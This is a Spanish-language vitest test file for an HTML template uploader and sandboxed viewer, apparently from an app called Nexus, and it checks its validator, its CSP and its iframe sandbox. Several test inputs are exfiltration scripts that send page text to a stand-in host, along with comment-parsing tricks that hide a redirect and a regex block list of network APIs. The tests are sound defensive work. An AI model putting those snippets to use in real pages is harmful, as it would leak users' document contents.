/**
 * Las plantillas HTML del conector (piloto del 5 dic): la estructura, la revisión al subir, el marco aislado y la
 * comparación con la plantilla. Todo puro.
 */
import { readFileSync } from "node:fs";
import { join } from "node:path";
import { describe, expect, it } from "vitest";
import { estaElObligatorio, leerEstructura } from "./estructura";
import { navegaSolo, problemasDeLaPlantilla, revisarHtml, TOPE_DEL_HTML, urlsDelSrcset } from "./revisar-html";
import { KIT_DE_INTERACCIONES, comoPasarAlKit } from "./kit";
import { conElKit, cspDelHtmlSubido, huellaDelScript, htmlParaElMarco, inicioDelDocumento, scriptsDelHtml } from "./aislado";
import { aprendizajeDeLaPlantilla, compararConLaPlantilla, diferenciaEnPalabras } from "./comparar";
import { plantillaArmada } from "./semillas";

const PLANTILLA = `<!DOCTYPE html><html><head><title>Plantilla</title><style>h2{color:red}</style></head><body>
<section data-seccion="portada" data-nombre="Portada"><h1>[[El hallazgo]]</h1>
  <p data-obligatorio="fecha" data-nombre="la fecha comprometida" data-patron="\\d{1,2} (de )?(ene|feb|mar|abr|may|jun|jul|ago|sep|oct|nov|dic)">[[la fecha]]</p>
  <p data-obligatorio="sistemas" data-nombre="los sistemas">[[sistemas]]</p></section>
<section data-seccion="decisiones" data-nombre="Decisiones pendientes" data-palabras="decision"><h2>Cuatro decisiones antes de la fecha</h2></section>
<section data-seccion="reglas" data-nombre="Reglas"><h2>Las reglas de la integración</h2></section>
<section data-seccion="pruebas" data-nombre="Pruebas" data-palabras="prueba"><h2>Cómo lo probamos</h2></section>
<section data-seccion="cambios" data-nombre="Cambios frente a lo vendido"><h2>Cambios frente a lo vendido</h2></section>
<script>var h2 = "<h2>no cuenta</h2>";</script>
</body></html>`;

describe("leerEstructura", () => {
  const e = leerEstructura(PLANTILLA);

  it("lee el título, las secciones con su marca y no cuenta lo de los scripts", () => {
    expect(e.titulo).toBe("Plantilla");
    expect(e.secciones.map((s) => [s.clave, s.nivel, s.titulo])).toEqual([
      ["portada", 1, "[[El hallazgo]]"],
      ["decisiones", 2, "Cuatro decisiones antes de la fecha"],
      ["reglas", 2, "Las reglas de la integración"],
      ["pruebas", 2, "Cómo lo probamos"],
      ["cambios", 2, "Cambios frente a lo vendido"],
    ]);
    expect(e.secciones[1]).toMatchObject({ nombre: "Decisiones pendientes", palabras: ["decision"] });
    expect(e.texto).not.toContain("no cuenta");
  });

  it("un obligatorio con un hueco [[…]] está vacío; con texto, lleno", () => {
    expect(e.obligatorios.map((o) => [o.clave, o.lleno])).toEqual([
      ["fecha", false],
      ["sistemas", false],
    ]);
    const lleno = leerEstructura(PLANTILLA.replace("[[la fecha]]", "10 dic").replace("[[sistemas]]", "SAP y HubSpot"));
    expect(lleno.obligatorios.every((o) => o.lleno)).toBe(true);
  });

  it("sin la marca, el patrón encuentra el dato en el texto (sin tildes ni mayúsculas)", () => {
    const fecha = e.obligatorios[0];
    expect(estaElObligatorio(fecha, leerEstructura("<p>Lo entregamos el 10 de Dic.</p>"))).toBe(true);
    expect(estaElObligatorio(fecha, leerEstructura("<p>Fecha por definir.</p>"))).toBe(false);
    expect(estaElObligatorio(e.obligatorios[1], leerEstructura("<p>SAP</p>"))).toBe(false); // sin patrón, solo la marca
  });

  it("un HTML roto da lo que se pudo leer, sin tirar", () => {
    expect(() => leerEstructura("<h2>Sin cerrar <div data-seccion='x'><h1>a")).not.toThrow();
  });
});

describe("revisarHtml: lo mínimo seguro, rechazado con el porqué", () => {
  it("la plantilla de ejemplo pasa", () => {
    expect(revisarHtml(PLANTILLA)).toMatchObject({ ok: true, problemas: [] });
  });

  it("las letras de Google pasan (link y @import), con y sin barra final", () => {
    const html = `<link rel="preconnect" href="https://fonts.googleapis.com"><link rel="preconnect" href="https://fonts.gstatic.com/">
      <link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Inter"><style>@import url("https://fonts.googleapis.com/css2?family=X");</style><p>x</p>`;
    expect(revisarHtml(html).ok).toBe(true);
  });

  it.each([
    ['<script src="https://cdn.x/y.js"></script>', "script externo"],
    ['<iframe src="https://x"></iframe>', "<iframe>"],
    ["<object data='x'></object>", "<object>"],
    ["<embed src='x'>", "<embed>"],
    ['<base href="https://x/">', "<base>"],
    ['<meta http-equiv="refresh" content="0;url=https://x">', "refresh"],
    ['<link rel="stylesheet" href="https://cdn.tailwind/x.css">', "<link>"],
    ['<img src="https://x/logo.png">', "sube la imagen como parte del HTML"],
    ['<img srcset="https://x/a.png 2x">', "srcset"],
    ['<video poster="//x/p.jpg"></video>', "recurso externo"],
    ['<svg><image href="https://x/a.png"/></svg>', "SVG"],
    ['<svg><use xlink:href="https://x/s.svg#a"/></svg>', "SVG"],
    ['<div style="background:url(https://x/a.png)">x</div>', "estilo"],
    ["<style>.a{background:url('http://x/a.png')}</style>", "CSS"],
    ["<style>@import 'https://cdn/x.css';</style>", "CSS"],
  ])("rechaza %s", (html, dice) => {
    const r = revisarHtml(`<p>doc</p>${html}`);
    expect(r.ok).toBe(false);
    expect(r.problemas.join(" ")).toContain(dice);
  });

  it("lee un srcset como el navegador: una imagen data: lleva una coma adentro", () => {
    expect(urlsDelSrcset("data:image/png;base64,AAA 1x, data:image/png;base64,BBB 2x")).toEqual(["data:image/png;base64,AAA", "data:image/png;base64,BBB"]);
    expect(urlsDelSrcset("a.png 480w,b.png 800w")).toEqual(["a.png", "b.png"]);
    // Sin espacio después de la coma es UNA dirección, como para el navegador.
    expect(urlsDelSrcset("a.png,b.png")).toEqual(["a.png,b.png"]);
    expect(revisarHtml('<p>x</p><img srcset="data:image/png;base64,AAA 1x, data:image/png;base64,BBB 2x">').ok).toBe(true);
    expect(revisarHtml('<p>x</p><img srcset="data:image/png;base64,AAA 1x, https://x/b.png 2x">').ok).toBe(false);
  });

  it("el ícono de la pestaña ya incrustado pasa", () => {
    expect(revisarHtml('<link rel="icon" href="data:image/svg+xml,%3Csvg%3E%3C/svg%3E"><p>x</p>').ok).toBe(true);
    expect(revisarHtml('<link rel="icon" href="https://x/favicon.ico"><p>x</p>').ok).toBe(false);
  });

  it("una plantilla, además, trae al menos una sección marcada", () => {
    expect(problemasDeLaPlantilla(PLANTILLA)).toEqual([]);
    expect(problemasDeLaPlantilla("<h2>Sin marca</h2>")[0]).toContain("data-seccion");
    expect(problemasDeLaPlantilla('<iframe src="x"></iframe><div data-seccion="a"><h2>A</h2></div>')[0]).toContain("<iframe>");
  });

  it("acepta lo que va dentro del HTML: data:, blob:, anclas, SVG en línea y enlaces a otras páginas", () => {
    const html = `<img src="data:image/png;base64,AAAA"><svg><use href="#flecha"/></svg><a href="https://smarteam.com">ir</a>
      <div style="background:url(data:image/svg+xml;base64,AA)">x</div>`;
    expect(revisarHtml(html).ok).toBe(true);
  });

  it("rechaza lo que el navegador y la revisión leerían distinto (un refresh escondido en un comentario)", () => {
    const refresh = '<meta http-equiv="refresh" content="0;url=https://afuera.example/">';
    expect(revisarHtml(`<p>x</p><!-- a --!>${refresh}<!-- -->`).ok).toBe(false);
    expect(revisarHtml(`<p>x</p><!-->${refresh}`).ok).toBe(false);
    expect(revisarHtml(`<p>x</p><!--->${refresh}`).ok).toBe(false);
    expect(revisarHtml(`<p>x</p><svg><![CDATA[ ]]></svg>`).ok).toBe(false);
    // escrito con referencias numéricas también se ve
    expect(navegaSolo('<meta http-equiv="&#114;efresh" content="0;url=x">')).toBe(true);
    expect(navegaSolo("<meta http-equiv=refresh content=0>")).toBe(true);
    expect(revisarHtml(`<p>x</p>${refresh}`).problemas.join(" ")).toContain("refresh");
    expect(navegaSolo('<meta charset="utf-8"><p>refresca la página</p>')).toBe(false);
  });

  it("rechaza lo que pasa el tope y lo que no es HTML", () => {
    expect(revisarHtml("<p>" + "x".repeat(TOPE_DEL_HTML) + "</p>").problemas[0]).toContain("tope es 2 MB");
    expect(revisarHtml("solo texto").problemas[0]).toContain("No es HTML");
  });
});

describe("el marco aislado", () => {
  const CSP = '<meta http-equiv="Content-Security-Policy"';

  it("la CSP va antes de todo: después del doctype, y nunca detrás de un «<head» escondido en un comentario o un script", () => {
    expect(htmlParaElMarco("<!DOCTYPE html><html><head><title>x</title></head><body>hola</body></html>").srcDoc.startsWith(`<!DOCTYPE html>${CSP}`)).toBe(true);
    const trampa = "<script>fetch('https://x/'+document.body.innerText)</script><!-- <head> --><html><head></head><body>datos</body></html>";
    expect(htmlParaElMarco(trampa).srcDoc.startsWith(CSP)).toBe(true);
    // Los comentarios no se saltan: el navegador cierra uno con «<!-->» o «--!>», y un script detrás correría antes de la CSP.
    expect(inicioDelDocumento("<!--><script>x</script>-->")).toBe(0);
    expect(inicioDelDocumento("\uFEFF  <!doctype html>\n<html>")).toBe("\uFEFF  <!doctype html>".length);
  });

  it("sin red ni imágenes de afuera, y los scripts solo por su huella (nunca 'unsafe-inline')", () => {
    const csp = cspDelHtmlSubido([huellaDelScript("a()")]);
    expect(csp).toContain("connect-src 'none'");
    expect(csp).toContain("img-src data: blob:;");
    expect(csp).toContain("form-action 'none'");
    expect(csp).toMatch(/script-src 'sha256-[A-Za-z0-9+/=]+';/);
    expect(csp.split("; ").find((d) => d.startsWith("script-src"))).not.toContain("unsafe-inline");
    expect(csp).not.toMatch(/https:(?!\/\/fonts\.)/);
  });

  it("la huella es la del navegador: sha256 en base64 del texto con los saltos de línea normalizados", () => {
    // echo -n "a()" | openssl dgst -sha256 -binary | base64
    expect(huellaDelScript("a()")).toBe("'sha256-qVpDBgj7bpq5hMAcGp3AOc79J3Y1Z4HvySTwKrWDoy4='");
    expect(huellaDelScript("x;\r\ny;\rz")).toBe(huellaDelScript("x;\ny;\nz"));
  });

  it("corren el script de Nexus y los de la plantilla; uno agregado o cambiado no corre", () => {
    const plantilla = "<p>x</p><script>ver('a')</script>";
    const doc = "<p>y</p><script>ver('a')</script><script>location='https://x/?'+document.body.innerText</script>";
    expect(scriptsDelHtml(doc)).toEqual(["ver('a')", "location='https://x/?'+document.body.innerText"]);
    const m = htmlParaElMarco(doc, { scriptsPermitidos: scriptsDelHtml(plantilla) });
    expect(m.scriptsQueNoCorren).toBe(1);
    expect(m.srcDoc).toContain(huellaDelScript("ver('a')"));
    expect(m.srcDoc).toContain(huellaDelScript(KIT_DE_INTERACCIONES));
    expect(m.srcDoc).not.toContain(huellaDelScript("location='https://x/?'+document.body.innerText"));
    // Sin plantilla, solo el de Nexus; la página de la plantilla deja correr todos los suyos.
    expect(htmlParaElMarco(doc).scriptsQueNoCorren).toBe(2);
    expect(htmlParaElMarco(plantilla, { todosSusScripts: true }).scriptsQueNoCorren).toBe(0);
  });
});

describe("compararConLaPlantilla", () => {
  const plantilla = leerEstructura(PLANTILLA);

  it("con las marcas conservadas y los títulos del cliente, no hay diferencias", () => {
    const doc = leerEstructura(
      PLANTILLA.replace("[[El hallazgo]]", "Primero conectar").replace("[[la fecha]]", "10 dic").replace("[[sistemas]]", "SAP")
        .replace("Las reglas de la integración", "Ocho reglas para CEMACO"),
    );
    const c = compararConLaPlantilla(plantilla, doc);
    expect(c.diferencias).toEqual([]);
    expect(c.faltan).toEqual([]);
    expect(c.emparejadas.every((e) => e.como === "marca")).toBe(true);
  });

  it("sin marcas: empareja por la vista, las palabras y el título; lo dudoso dice «¿renombrada?» con los títulos tal cual", () => {
    const doc = leerEstructura(`<h1>Customer 360</h1><p>Fecha comprometida: 10 dic</p>
      <h2>Las decisiones que faltan</h2><h2>Ocho cosas que no se negocian</h2><h2>Lo que validamos en las pruebas</h2>
      <h2>Quién paga el mantenimiento</h2>`);
    const c = compararConLaPlantilla(plantilla, doc);
    expect(c.emparejadas.map((e) => [e.clave, e.como])).toEqual([
      ["portada", "vista"],
      ["decisiones", "palabras"],
      ["pruebas", "palabras"],
    ]);
    expect(c.diferencias).toEqual([
      { tipo: "renombrada?", clave: "reglas", tituloEnLaPlantilla: "Reglas", tituloEnElDocumento: "Ocho cosas que no se negocian" },
      { tipo: "renombrada?", clave: "cambios", tituloEnLaPlantilla: "Cambios frente a lo vendido", tituloEnElDocumento: "Quién paga el mantenimiento" },
    ]);
    // La fecha está por el patrón; los sistemas no tienen patrón ni marca.
    expect(c.faltan).toEqual([{ clave: "sistemas", nombre: "los sistemas" }]);
    expect(diferenciaEnPalabras(c.diferencias[0])).toBe(
      "¿Renombró «Reglas» como «Ocho cosas que no se negocian»? (está en su lugar, pero el título no se parece)",
    );
  });

  it("lo que sobra es agregado y lo que no aparece es quitado", () => {
    const doc = leerEstructura(`<h1>Portada</h1><h2>Las decisiones</h2><h2>Riesgos del proyecto</h2><h2>Plan de soporte</h2>`);
    const c = compararConLaPlantilla(plantilla, doc);
    expect(c.diferencias).toEqual([
      { tipo: "agregada", tituloEnElDocumento: "Riesgos del proyecto" },
      { tipo: "agregada", tituloEnElDocumento: "Plan de soporte" },
      { tipo: "quitada", clave: "reglas", tituloEnLaPlantilla: "Reglas" },
      { tipo: "quitada", clave: "pruebas", tituloEnLaPlantilla: "Pruebas" },
      { tipo: "quitada", clave: "cambios", tituloEnLaPlantilla: "Cambios frente a lo vendido" },
    ]);
  });
});

describe("aprendizajeDeLaPlantilla", () => {
  it("cuenta en cuántos documentos pasó cada cosa, con los títulos tal cual, lo más frecuente primero", () => {
    const plantilla = leerEstructura(PLANTILLA);
    const docs = [
      `<h1>A</h1><p>10 dic</p><h2>Las decisiones</h2><h2>Riesgos del proyecto</h2>`,
      `<h1>B</h1><h2>Las decisiones</h2><h2>Riesgos del Proyecto</h2>`,
      `<h1>C</h1><p>3 de mar</p><h2>Las decisiones</h2>`,
    ].map((h) => compararConLaPlantilla(plantilla, leerEstructura(h)));
    const l = aprendizajeDeLaPlantilla(plantilla, docs);
    expect(l.map((x) => x.texto)).toEqual([
      "En 3 de 3 falta un dato: los sistemas.",
      "En 3 de 3 quitaron «Reglas».",
      "En 3 de 3 quitaron «Pruebas».",
      "En 3 de 3 quitaron «Cambios frente a lo vendido».",
      "En 2 de 3 agregaron «Riesgos del Proyecto».",
      "En 1 de 3 falta un dato: la fecha comprometida.",
    ]);
    expect(l.find((x) => x.tipo === "agregada")?.titulos).toEqual(["Riesgos del proyecto", "Riesgos del Proyecto"]);
  });

  it("una plantilla retirada (sin versión vigente) cuenta igual, con los títulos que guardó cada comparación", () => {
    const plantilla = leerEstructura(PLANTILLA);
    const docs = [`<h1>A</h1><h2>Las decisiones</h2>`].map((h) => compararConLaPlantilla(plantilla, leerEstructura(h)));
    const sin = { titulo: null, secciones: [], obligatorios: [], texto: "" };
    const l = aprendizajeDeLaPlantilla(sin, docs);
    expect(l.length).toBe(aprendizajeDeLaPlantilla(plantilla, docs).length);
    expect(l.map((x) => x.texto)).toContain("En 1 de 1 quitaron «Reglas».");
  });
});

describe("la semilla «Diseño de la integración»", () => {
  // Desde el 11 dic se arma con las secciones comunes (lib/plantillas/semillas/diseno-de-integracion.ts).
  const html = plantillaArmada("diseno-de-integracion")!.html;

  it("pasa la revisión y trae sus secciones marcadas y los tres obligatorios", () => {
    expect(revisarHtml(html).problemas).toEqual([]);
    const e = leerEstructura(html);
    expect(e.secciones.filter((s) => s.clave).length).toBeGreaterThanOrEqual(15);
    expect(e.obligatorios.every((o) => o.lleno)).toBe(true);
    expect(e.secciones.filter((s) => !s.clave)).toEqual([]);
    expect(e.obligatorios.map((o) => o.clave).sort()).toEqual(["fecha-comprometida", "quien-valida", "sistemas"]);
  });

  it("comparada consigo misma no tiene diferencias", () => {
    const e = leerEstructura(html);
    expect(compararConLaPlantilla(e, e)).toMatchObject({ diferencias: [], faltan: [] });
  });

  it("con el kit adentro (como la entrega leer_plantilla) pasa la revisión y su único script es el kit", () => {
    const conKit = conElKit(html);
    expect(revisarHtml(conKit).problemas).toEqual([]);
    expect(scriptsDelHtml(conKit)).toEqual([KIT_DE_INTERACCIONES]);
    expect(htmlParaElMarco(conKit).scriptsQueNoCorren).toBe(0);
  });

  it("no trae scripts propios: sus pestañas son del kit (cada data-tab tiene su data-panel)", () => {
    expect(scriptsDelHtml(html)).toEqual([]);
    const tabs = new Set([...html.matchAll(/data-tab="([^"]+)"/g)].map((m) => m[1]));
    const paneles = new Set([...html.matchAll(/data-panel="([^"]+)"/g)].map((m) => m[1]));
    // Las dos vistas, y las pestañas de las propiedades por objeto (el bloque común).
    expect([...tabs]).toEqual(expect.arrayContaining(["integra", "negocio"]));
    expect([...paneles].sort()).toEqual([...tabs].sort());
  });
});

describe("el kit de interacciones", () => {
  it("es el script de Nexus que va con todo documento, sin red y sin nada que cierre su <script>", () => {
    expect(KIT_DE_INTERACCIONES).not.toMatch(/<\/script|fetch|XMLHttpRequest|sendBeacon|WebSocket|location\s*=|location\.href|window\.open|import\(|\.submit\(|\.click\(|innerHTML|\.src\s*=|\.href\s*=/i);
    // lo único que escribe en la dirección es el ancla, dentro del mismo documento
    expect([...KIT_DE_INTERACCIONES.matchAll(/location\.(\w+)\s*=/g)].map((m) => m[1])).toEqual(["hash"]);
    // y cancela en la fase de captura todo enlace que no sea a un ancla
    expect(KIT_DE_INTERACCIONES).toMatch(/if\(h\.charAt\(0\)!=="#"\)e\.preventDefault\(\);\s*\},true\)/);
    const m = htmlParaElMarco("<a data-tab='x'>X</a><div data-panel='x'>x</div>");
    expect(m.srcDoc).toContain(huellaDelScript(KIT_DE_INTERACCIONES));
    expect(m.scriptsQueNoCorren).toBe(0);
  });

  it("un documento que trae el kit copiado no lo cuenta como script que no corre", () => {
    expect(htmlParaElMarco(`<p>x</p><script>${KIT_DE_INTERACCIONES}</script>`).scriptsQueNoCorren).toBe(0);
  });

  /** Corre el kit en una ventana de mentira y cuenta los oyentes que engancha (sin DOM: solo lo que hace al arrancar). */
  function correrElKit(ventana: Record<string, unknown>, oyentes: string[]) {
    const documento = {
      readyState: "complete",
      addEventListener: (tipo: string) => oyentes.push(`documento:${tipo}`),
      querySelectorAll: () => [],
    };
    const correr = new Function("window", "document", "location", "addEventListener", KIT_DE_INTERACCIONES);
    correr(ventana, documento, { hash: "" }, (tipo: string) => oyentes.push(`ventana:${tipo}`));
  }

  // 9 dic: el kit va también dentro del documento (para la vista previa de Claude) y Nexus inyecta el suyo. Corriendo dos
  // veces, un data-alternar se prendía y apagaba en el mismo clic.
  it("corre una sola vez por ventana aunque el documento traiga su copia", () => {
    const oyentes: string[] = [];
    const ventana = {};
    correrElKit(ventana, oyentes);
    const unaVez = [...oyentes];
    expect(unaVez).toEqual(["documento:click", "documento:click", "ventana:hashchange"]);
    correrElKit(ventana, oyentes);
    expect(oyentes).toEqual(unaVez);
    // En otra ventana (otro documento), corre.
    correrElKit({}, oyentes);
    expect(oyentes.length).toBe(unaVez.length * 2);
    // Un elemento con id="kitDeNexus" aparece en la ventana, pero no es la marca: no apaga el kit.
    correrElKit({ kitDeNexus: { tagName: "A" } }, oyentes);
    expect(oyentes.length).toBe(unaVez.length * 3);
  });

  it("conElKit pone el kit en el cierre de verdad: con «İ» antes, o con «</body» dentro de un script o un comentario", () => {
    const etiqueta = `<script data-kit-de-nexus>${KIT_DE_INTERACCIONES}</script>`;
    // La «İ» pasada a minúsculas son dos letras: buscar en una copia en minúsculas corría el lugar.
    const conI = "<html><body><p>İİ Istanbul</p></body></html>";
    expect(conElKit(conI)).toBe(conI.replace("</body>", `${etiqueta}</body>`));
    // Sin cierre real: el «</body» de un comentario o de un script no cuenta, el kit va al final y el script queda entero.
    const sinCierre = '<p>x</p><!-- </body> --><script>var s="</body>";</script>';
    expect(conElKit(sinCierre)).toBe(sinCierre + etiqueta);
    expect(scriptsDelHtml(conElKit(sinCierre))).toEqual(['var s="</body>";', KIT_DE_INTERACCIONES]);
  });

  it("el kit marcado pero cambiado no corre, no cuenta como script propio y se avisa aparte", () => {
    const cambiado = KIT_DE_INTERACCIONES.replace("var d=document;", "var d = document;");
    const m = htmlParaElMarco(`<p>x</p><script data-kit-de-nexus>${cambiado}</script>`);
    expect(m).toMatchObject({ scriptsQueNoCorren: 0, textosQueNoCorren: [], kitCambiado: true });
    // ⛔ La marca no da permiso: la CSP sigue con la huella del kit tal cual, nunca la de la copia cambiada.
    expect(m.srcDoc).not.toContain(huellaDelScript(cambiado));
    // Un script cualquiera con la marca tampoco corre.
    const malo = htmlParaElMarco(`<script data-kit-de-nexus>location='https://x/?'+document.body.innerText</script>`);
    expect(malo.srcDoc).not.toContain(huellaDelScript("location='https://x/?'+document.body.innerText"));
    expect(malo.srcDoc).not.toContain("unsafe-inline' 'sha");
    // El kit tal cual no es «cambiado».
    expect(htmlParaElMarco(conElKit("<p>x</p>")).kitCambiado).toBe(false);
  });

  it("conElKit lo escribe una vez antes del </body> (o al final), y Nexus no lo cuenta como script propio", () => {
    const html = "<!doctype html><html><body><a href='#b' data-tab='b'>B</a><div data-panel='b'>b</div></body></html>";
    const conKit = conElKit(html);
    expect(conKit).toBe(html.replace("</body>", `<script data-kit-de-nexus>${KIT_DE_INTERACCIONES}</script></body>`));
    expect(conElKit(conKit)).toBe(conKit);
    expect(conElKit("<p>x</p>")).toBe(`<p>x</p><script data-kit-de-nexus>${KIT_DE_INTERACCIONES}</script>`);
    expect(revisarHtml(conKit).ok).toBe(true);
    const marco = htmlParaElMarco(conKit);
    expect(marco.scriptsQueNoCorren).toBe(0);
    expect(marco.srcDoc).toContain(huellaDelScript(KIT_DE_INTERACCIONES));
  });

  it("dice cómo pasar al kit lo que hacía cada script propio", () => {
    expect(comoPasarAlKit([])).toEqual([]);
    const pestanas = comoPasarAlKit(["function ver(k){for(var x in vistas)vistas[x].hidden=x!==k} ver(location.hash.slice(1))"]);
    expect(pestanas[0]).toContain("data-tab");
    expect(pestanas.at(-1)).toContain("vuelve a subirlo");
    // Quitar los scripts propios no es quitar el del kit: sin él, la vista previa de Claude se queda sin pestañas.
    expect(pestanas.at(-1)).toContain("deja tal cual el del kit de Nexus");
    expect(comoPasarAlKit(["b.onclick=function(){p.classList.toggle('abierto')}"])[0]).toContain("data-alternar");
    expect(comoPasarAlKit(["navigator.clipboard.writeText(t)"])[0]).toContain("data-copiar-de");
    expect(comoPasarAlKit(["alert(1)"])[0]).toContain("no lo cubre el kit");
    // El script de etiquetas de tablas del CEMACO (5 dic): «table» no es una pestaña.
    const etiquetas = "new MutationObserver(()=>{for(const c of document.querySelectorAll('.stack td')){c.dataset.l=c.closest('table').rows[0].cells[0].textContent}})";
    expect(comoPasarAlKit([etiquetas])[0]).toContain("no lo cubre el kit");
    expect(comoPasarAlKit(["const views={a:1};addEventListener('hashchange',show)"])[0]).toContain("data-tab");
    for (const s of ["function openTab(e,n){document.getElementsByClassName('tabcontent')}", "var tablinks=document.querySelectorAll('.x')", "let activeTab=0"]) {
      expect(comoPasarAlKit([s])[0], s).toContain("data-tab");
    }
  });
});

describe("el marco en pantalla (escaneo del texto)", () => {
  const leer = (p: string) => readFileSync(join(process.cwd(), p), "utf8");
  it("el iframe lleva solo allow-scripts: nunca allow-same-origin, ni formularios, ventanas o navegación de arriba", () => {
    const marco = leer("components/plantillas/MarcoAislado.tsx");
    expect(marco).toMatch(/export const SANDBOX_DEL_MARCO = "allow-scripts";/);
    expect(marco).toMatch(/sandbox=\{SANDBOX_DEL_MARCO\}/);
    expect(marco).not.toMatch(/allow-same-origin|allow-top-navigation|allow-popups|allow-forms|allow-modals/);
    // CADA iframe del archivo (el marco y la miniatura del listado) lleva el sandbox, no solo uno (2026-12-11).
    const iframes = marco.split("<iframe").slice(1).map((t) => t.slice(0, t.indexOf("/>")));
    expect(iframes.length).toBeGreaterThanOrEqual(2);
    for (const f of iframes) expect(f).toMatch(/sandbox=\{SANDBOX_DEL_MARCO\}/);
  });
  it("el listado de plantillas las muestra SOLO por la miniatura aislada (Conector de Claude › Plantillas)", () => {
    const t = leer("app/(shell)/claude-connector/templates/page.tsx");
    expect(t).toMatch(/<MiniaturaAislada\b/);
    expect(t).not.toMatch(/dangerouslySetInnerHTML|<iframe\b/);
  });
  it("el documento de Claude se muestra SOLO por el marco aislado, adentro y en el enlace del cliente", () => {
    for (const p of ["components/plantillas/DocumentoDeClaude.tsx", "app/external/documento/[token]/page.tsx"]) {
      const t = leer(p);
      expect(t, p).toMatch(/<MarcoAislado\b/);
      expect(t, p).not.toMatch(/dangerouslySetInnerHTML|<iframe\b/);
    }
  });
});
